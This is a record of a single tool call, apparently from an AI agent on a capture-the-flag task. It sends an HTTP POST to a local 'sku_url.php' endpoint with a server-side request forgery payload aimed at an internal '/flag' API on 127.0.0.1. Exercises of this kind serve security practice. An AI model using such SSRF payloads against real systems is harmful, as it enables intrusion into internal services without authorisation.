# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, probe internal API endpoints for flag via SSRF on sku_url.php","directly_call_identifier":"ssrf_internal_api_flag_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"url=http://127.0.0.1:4455/flag","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

